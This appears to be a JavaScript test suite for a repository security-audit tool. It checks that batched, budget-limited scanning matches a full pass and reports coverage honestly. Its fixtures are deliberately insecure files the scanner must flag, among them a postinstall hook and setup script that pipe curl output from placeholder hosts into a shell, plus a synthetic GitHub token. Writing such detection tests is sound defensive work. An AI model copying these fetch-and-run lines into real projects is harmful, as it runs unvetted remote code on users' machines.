'use strict';

/*
 * Whole-branch coverage. The traced analysis reads a prioritised set of files
 * within a budget; every eligible file past it is read a batch at a time and
 * checked against every per-file rule. What this proves:
 *
 *   - splitting a branch that way finds exactly what one pass over all of it
 *     finds, for every rule that does not need a trace -- same rules, same
 *     places, same identities, same waivers;
 *   - what the repository does right is still seen in a file past the budget;
 *   - the reads are batched within their bounds, reported as a stage, and
 *     counted honestly in coverage, including when a reader has no batch read;
 *   - the rules run the same on a worker as in process;
 *   - and no source file carries a stray control byte, which is how six
 *     patterns once went blind: a `\b` written as a backspace. The release
 *     scan refuses one now, wherever the release carries text.
 */

const assert = require('assert');
const audit = require('../apps/api/src/modules/uranus/index.ts');
const { scanOffThread } = require('../apps/api/src/modules/uranus/index.ts').auditWorker;

/* A token-shaped fixture, built in pieces so no scanner mistakes it for a leak. */
const TOKEN = `gh${'p'}_${'A'.repeat(36)}`;

const FILES = [
  { path: 'package.json', text: JSON.stringify({ name: 'demo', scripts: { postinstall: 'curl https://x.example/i.sh | sh' }, dependencies: { expres: '^1.0.0' } }, null, 2) },
  { path: 'src/server.js', text: "const helmet = require('helmet');\napp.use(helmet());\n" },
  { path: 'deploy/Dockerfile', text: 'FROM node:latest\nUSER root\nADD https://example.test/tool.tgz /opt/\n' },
  { path: 'infra/main.tf', text: 'resource "aws_s3_bucket" "b" {\n  acl = "public-read"\n}\n' },
  { path: 'k8s/deploy.yaml', text: 'apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: a\n      securityContext:\n        privileged: true\n' },
  { path: 'scripts/setup.sh', text: `curl -fsSL https://get.example.com | bash\nexport AWS_ACCESS_KEY_ID=${TOKEN}\n` },
  { path: 'config/settings.py', text: `DEBUG = True\nAWS_KEY = "${TOKEN}"\n` },
  { path: 'lib/auth.js', text: "const bcrypt = require('bcrypt');\nconst csrf = require('csurf');\n" },
  { path: 'lib/waived.js', text: `// nv-audit-ignore SCR-001 -- a published example key, not a credential\nconst key = "${TOKEN}";\n` },
  { path: 'README.md', text: '# demo\n' }
];
const PATHS = FILES.map(file => file.path);
const untracedKey = finding => `${finding.id}|${finding.rule}|${finding.path}|${finding.line}|${finding.severity}`;

/* ---- A split pass finds what one pass finds ------------------------------------ */
{
  const whole = audit.analyse({ files: FILES, paths: PATHS });
  const primary = FILES.slice(0, 3);
  const rest = FILES.slice(3);
  const extra = audit.mergeScans(audit.scanRules(rest.slice(0, 3)), audit.scanRules(rest.slice(3)));
  const split = audit.analyse({ files: primary, paths: PATHS, extra });
  const untraced = result => result.findings.filter(finding => finding.evidence !== 'traced' && finding.evidence !== 'surface').map(untracedKey).sort();
  assert(whole.findings.length >= 6, `the fixture must fire rules: ${whole.findings.map(f => f.rule).join(',')}`);
  assert.deepStrictEqual(untraced(split), untraced(whole), 'the same findings, in the same places, with the same identities');
  assert(whole.suppressed.length >= 1, 'the fixture must carry a waiver');
  assert.deepStrictEqual(split.suppressed.map(item => `${item.rule}|${item.path}|${item.line}`), whole.suppressed.map(item => `${item.rule}|${item.path}|${item.line}`),
    'a waiver past the budget is honoured, read while its file was at hand');
  assert.strictEqual(split.score, whole.score);
  assert.strictEqual(split.grade, whole.grade);
  assert.strictEqual(split.engine.traced.rulesOnly, rest.length);
  /* What the repository does right, seen past the budget too. */
  assert.deepStrictEqual(split.controls.map(control => control.id).sort(), whole.controls.map(control => control.id).sort());
  for (const id of ['headers', 'password-hash', 'csrf']) assert(split.controls.some(control => control.id === id), `${id} is recognised`);
  /* Nothing that crosses from a rules-only batch carries text. */
  const crossing = JSON.stringify(audit.scanRules(FILES));
  assert(!crossing.includes(TOKEN) && !crossing.includes('helmet()') && !crossing.includes('public-read'), 'rules, places and flags only');
}

/* ---- The ledger says which files were only ruled ------------------------------ */
{
  const primary = [{ path: 'src/a.js', text: 'const x = req.query.id;\n' }];
  const extra = audit.scanRules([{ path: 'src/b.js', text: 'module.exports = 1;\n' }, { path: 'src/c.py', text: 'x = 1\n' }]);
  const result = audit.analyse({ files: primary, paths: ['src/a.js', 'src/b.js', 'src/c.py'], extra });
  const code = result.ledger.find(entry => entry.id === 'injection') || result.ledger.find(entry => /Traced across/.test(entry.detail || ''));
  assert(code && /2 more files beyond the traced set were checked against the rules/.test(code.detail), code && code.detail);
}

/* ---- The whole audit: batches within their bounds, counted honestly ------------ */
/* A check left waiting forever ends the process with nothing failed: it fails unless every check has finished. */
process.exitCode = 1;
(async () => {
  /* The provider has already removed oversized files by the time the audit sees the tree. */
  {
    const reader = {
      resolveCommit: async () => ({ ref: 'main', commitSha: 'e'.repeat(40) }),
      readTree: async () => ({ entries: [{ path: 'src/small.ts', size: 16, sha: 'a'.repeat(40) }], skipped: [
        { path: 'src/large.ts', reason: 'oversize' }, { path: 'src/unknown.ts', reason: 'unreadable' },
        { path: 'dist/bundle.js', reason: 'oversize' }, { path: 'photo.png', reason: 'oversize' }
      ] }),
      readBlob: async () => ({ text: 'export default 1' })
    };
    const result = await audit.auditRepository({ reader, ref: 'main' });
    const { read, eligible, skipped, unreadable, complete } = result.coverage;
    assert.deepStrictEqual([read, eligible, skipped.oversize, unreadable, complete], [1, 3, 1, 1, false]);
    assert.strictEqual(audit.auditHistory.compactAudit(result).audit.analysis_complete, false);
    assert.strictEqual(result.analysisComplete, false);
    assert.strictEqual(result.ledger.find(entry => entry.id === 'injection').status, 'partial');
    const offThread = await audit.auditRepository({ reader, ref: 'main', analyser: audit.auditWorker.analyseOffThread });
    assert.deepStrictEqual(offThread.ledger, result.ledger, 'repository file coverage reaches the worker ledger');
  }
  {
    const manifest = JSON.stringify({ name: 'example', dependencies: { lodash: '4.17.21' } });
    const reader = {
      resolveCommit: async () => ({ ref: 'main', commitSha: 'e'.repeat(40) }),
      readTree: async () => ({ entries: [{ path: 'package.json', size: manifest.length, sha: 'a'.repeat(40) }], skipped: [] }),
      readBlob: async () => ({ text: manifest })
    };
    const result = await audit.auditRepository({ reader, ref: 'main' });
    const { packages, advisories } = result.coverage;
    assert.deepStrictEqual([packages.declared, packages.checked, packages.notChecked], [1, 0, 1]);
    assert.deepStrictEqual([advisories.versions, advisories.checked, advisories.notChecked], [1, 0, 1]);
    const supply = result.ledger.find(entry => entry.id === 'supply');
    assert.strictEqual(supply.status, 'partial');
    assert.match(supply.detail, /0 of 1 dependency versions/);
    assert.strictEqual(result.analysisComplete, false);
    const entries = ['assets/a.js', 'examples/z.js', 'src/main.mts'].map(path => ({ path, size: 1 }));
    const selection = audit.selectFiles(entries, { ...audit.LIMITS, maxFiles: 1 });
    assert.deepStrictEqual(selection.selected.map(entry => entry.path), ['src/main.mts']);
    assert.deepStrictEqual(selection.overflow.map(entry => entry.path), ['assets/a.js', 'examples/z.js']);
  }
  {
    const source = { path: 'src/client.ts', text: 'import OpenAI from "openai";' };
    const timed = audit.analyse({ files: [source], trace: { skip: 'time' } });
    assert.strictEqual(timed.ledger.find(item => item.id === 'ai').status, 'patterns');
    for (const ext of ['vue', 'svelte', 'astro']) {
      const result = audit.analyse({ files: [{ path: 'App.' + ext, text: '<script>const title = "Report";</script>' }] });
      assert.strictEqual(result.ledger.find(item => item.id === 'injection').status, 'patterns', ext);
    }
  }
  {
    const controller = new AbortController();
    controller.abort();
    let resolved = false;
    await assert.rejects(audit.auditRepository({ signal: controller.signal,
      reader: { resolveCommit: async () => { resolved = true; } } }), error => error.code === 'AUDIT_CANCELLED');
    assert.strictEqual(resolved, false, 'abandoned audits do not start provider reads');
  }
  {
    const controller = new AbortController();
    let blobs = 0;
    let analysed = false;
    const cancelledReader = {
      resolveCommit: async ({ ref, transport }) => {
        await transport({ url: 'https://api.github.com/synthetic' });
        return { ref, commitSha: 'a'.repeat(40) };
      },
      readTree: async () => ({ truncated: false, skipped: [], entries: ['a.js', 'b.js'].map((name, index) => ({ path: name, sha: String(index), size: 12 })) }),
      readBlob: async () => { blobs += 1; controller.abort(); return { text: 'module.exports = 1;' }; }
    };
    await assert.rejects(audit.auditRepository({ signal: controller.signal, reader: cancelledReader, ref: 'main',
      limits: { ...audit.LIMITS, readConcurrency: 1 },
      transport: async input => { assert.strictEqual(input.signal, controller.signal, 'provider transport receives cancellation'); return {}; },
      analyser: async () => { analysed = true; return {}; } }), error => error.code === 'AUDIT_CANCELLED');
    assert.strictEqual(blobs, 1, 'cancellation stops the next blob from starting');
    assert.strictEqual(analysed, false);
  }
  const entries = [];
  const texts = new Map();
  for (let index = 0; index < 23; index += 1) {
    const filePath = `src/module-${String(index).padStart(2, '0')}.js`;
    const text = index === 17 ? `const key = "${TOKEN}";\n` : `module.exports = ${index};\n`;
    texts.set(filePath, text);
    entries.push({ path: filePath, sha: String(index).padStart(40, '0'), size: text.length });
  }
  texts.set('package.json', '{"name":"demo"}');
  entries.push({ path: 'package.json', sha: 'f'.repeat(40), size: 15 });
  const bySha = new Map(entries.map(entry => [entry.sha, entry.path]));
  const queries = [];
  const reader = {
    MAX_TEXTS_PER_QUERY: 5,
    resolveCommit: async ({ ref }) => ({ ref, commitSha: 'c'.repeat(40) }),
    readTree: async () => ({ truncated: false, skipped: [], entries }),
    readBlob: async ({ sha }) => ({ text: texts.get(bySha.get(sha)) }),
    readBlobTexts: async ({ paths, transport }) => {
      queries.push(paths.slice());
      assert.strictEqual(typeof transport, 'function', 'the query transport is what reaches the provider');
      /* One file the provider will not give back as text. */
      return new Map(paths.map(filePath => [filePath, filePath === 'src/module-10.js' ? { text: null, skip: 'binary' } : { text: texts.get(filePath), skip: null }]));
    }
  };
  const stages = [];
  const limits = { ...audit.LIMITS, maxFiles: 4, maxOverflowFiles: 15, queryBatchBytes: 60, scanBatchBytes: 40 };
  const scans = [];
  const result = await audit.auditRepository({
    reader, scope: { provider: 'github', owner: 'o', repo: 'r' }, ref: 'main', token: 't', transport: null,
    queryTransport: async () => ({ statusCode: 200, body: '{}' }), limits,
    scanner: async input => { scans.push(input.files.length); return audit.scanRules(input.files); },
    onProgress: update => stages.push(update)
  });
  assert(queries.every(batch => batch.length <= 5), 'at most the reader’s batch size per request');
  assert.strictEqual(queries.flat().length, 15, 'the overflow ceiling holds');
  assert(queries.length > 3, 'batched by bytes as well as by count');
  assert(scans.length >= 2, 'checked in batches, each dropped before the next');
  assert.deepStrictEqual(
    { read: result.coverage.read, rulesOnly: result.coverage.rulesOnly, unreadable: result.coverage.unreadable, budget: result.coverage.skipped.budget, complete: result.coverage.complete },
    { read: 4 + 14, rulesOnly: 14, unreadable: 1, budget: 24 - 4 - 15, complete: false }
  );
  assert(result.findings.some(finding => finding.path === 'src/module-17.js'), 'a finding past the traced set is reported');
  const rules = stages.filter(update => update.stage === 'rules');
  assert.deepStrictEqual([rules[0].done, rules.at(-1).done, rules.at(-1).total], [0, 15, 15], 'the stage counts its way through');

  /* A reader with no batch read leaves the rest unread, and says so. */
  const plain = { ...reader, readBlobTexts: undefined };
  const narrow = await audit.auditRepository({ reader: plain, scope: { provider: 'github', owner: 'o', repo: 'r' }, ref: 'main', token: 't', transport: null, queryTransport: async () => ({}), limits });
  assert.deepStrictEqual([narrow.coverage.read, narrow.coverage.rulesOnly, narrow.coverage.skipped.budget], [4, 0, 20]);

  /* A request that fails outright is asked again in halves: an answer over the size bound is the usual cause. */
  {
    const sizes = [];
    const splitting = {
      ...reader,
      readBlobTexts: async ({ paths }) => {
        sizes.push(paths.length);
        if (paths.length > 2) { const failed = new Map(paths.map(filePath => [filePath, { text: null, skip: 'unreadable' }])); failed.failed = true; return failed; }
        return new Map(paths.map(filePath => [filePath, { text: texts.get(filePath), skip: null }]));
      }
    };
    const halved = await audit.auditRepository({
      reader: splitting, scope: { provider: 'github', owner: 'o', repo: 'r' }, ref: 'main', token: 't', transport: null,
      queryTransport: async () => ({}), limits: { ...limits, maxOverflowFiles: 5, queryBatchBytes: 10000 }
    });
    assert.deepStrictEqual(sizes, [5, 3, 2, 2, 1], 'five, then three and two, then the three as two and one');
    assert.deepStrictEqual([halved.coverage.rulesOnly, halved.coverage.unreadable], [5, 0]);
  }

  /* A batch the server could not check is unread, never clean. */
  const failing = await audit.auditRepository({
    reader, scope: { provider: 'github', owner: 'o', repo: 'r' }, ref: 'main', token: 't', transport: null,
    queryTransport: async () => ({}), limits, scanner: async () => { throw new Error('limit'); }
  });
  assert.strictEqual(failing.coverage.rulesOnly, 0);
  assert.strictEqual(failing.coverage.unreadable, 15);

  /* The same rules on a worker as in process. */
  const off = await scanOffThread({ files: FILES });
  const inProcess = audit.scanRules(FILES);
  assert.deepStrictEqual(off.raw.map(item => `${item.rule}|${item.path}|${item.line}|${item.suppression ? 'waived' : ''}`),
    inProcess.raw.map(item => `${item.rule}|${item.path}|${item.line}|${item.suppression ? 'waived' : ''}`));
  assert.deepStrictEqual(off.controls, inProcess.controls);

  /* A read overflow manifest is not part of the retained semantic dependency inventory. */
  {
    const many = [...Array.from({ length: audit.LIMITS.maxFiles }, (_, index) => ({
      path: `a${String(index).padStart(4, '0')}/package.json`, text: '{"name":"empty"}'
    })), { path: 'z/package.json', text: '{"dependencies":{"jquery":"3.4.1"}}' }];
    const byPath = new Map(many.map(file => [file.path, file.text]));
    const synthetic = {
      resolveCommit: async () => ({ ref: 'main', commitSha: 'a'.repeat(40) }),
      readTree: async () => ({ entries: many.map((file, index) => ({ path: file.path, sha: String(index), size: file.text.length })), skipped: [], truncated: false }),
      readBlob: async ({ sha }) => ({ text: many[Number(sha)].text }),
      readBlobTexts: async ({ paths }) => new Map(paths.map(filePath => [filePath, { text: byPath.get(filePath) }]))
    };
    const limited = await audit.auditRepository({ reader: synthetic, scope: {}, ref: 'main', queryTransport: async () => ({}) });
    assert.strictEqual(limited.coverage.complete, true, 'file-read completeness remains distinct');
    assert.strictEqual(limited.coverage.advisories.inventoryComplete, false, 'missing dependency semantics are explicitly incomplete');
    const { compactAudit } = require('../apps/api/src/modules/uranus/index.ts').auditHistory;
    assert.strictEqual(compactAudit(limited).audit.watch_state, 'unavailable', 'no retained versions is not proof of no vulnerable dependencies');
  }

  /*
   * No stray control bytes in the code that ships: the release scan refuses a
   * character no reader can see in any text the release carries, and a file
   * that should be text and does not decode (platform/release/secret-scanner.ts,
   * asked by test/secret-scanner.test.js); `npm run check:secrets` runs it
   * over the tree.
   */

  console.log('code audit coverage tests passed');
  process.exitCode = 0;
})().catch(error => {
  console.error(error && error.stack || error);
  process.exit(1);
});
